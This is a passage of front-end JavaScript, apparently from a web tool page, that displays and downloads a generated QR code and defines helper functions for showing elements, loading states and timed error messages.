        <img src="${qrUrl}" alt="QR Code" style="max-width: 220px; width: 100%; border-radius: 12px; box-shadow: 0 5px 20px rgba(0,0,0,0.12);">
        <p style="margin-top: 10px; opacity: 0.8; word-break: break-all;">${escapeCVHtml(text)}</p>
    `;
    document.getElementById('qrImageContainer').innerHTML = html;
    showElement('qrResult');
    hideElement('qrError');
    showToast('📱 QR Code generated!');
}

function downloadQRCode() {
    const img = document.querySelector('#qrImageContainer img');
    if (img) {
        const link = document.createElement('a');
        link.download = 'qrcode.png';
        link.href = img.src;
        link.click();
        showToast('📸 QR Code downloaded!');
    } else {
        showError('qrError', '⚠️ No QR Code to download');
    }
}

// ==================== UTILITY FUNCTIONS ====================
function showLoading(elementId, show) {
    const element = document.getElementById(elementId);
    if (element) element.style.display = show ? 'flex' : 'none';
}

function showElement(elementId) {
    const element = document.getElementById(elementId);
    if (element) element.style.display = 'block';
}

function hideElement(elementId) {
    const element = document.getElementById(elementId);
    if (element) element.style.display = 'none';
}

function showError(elementId, message) {
    const element = document.getElementById(elementId);
    if (element) {
        element.innerHTML = message + '<br><br><span style="font-size:0.9em;"><i class="fas fa-crown"></i> DEVELOPED BY @TH3Cen_cee</span>';
        element.style.display = 'block';
        setTimeout(() => { element.style.display = 'none'; }, 4000);
    }
}
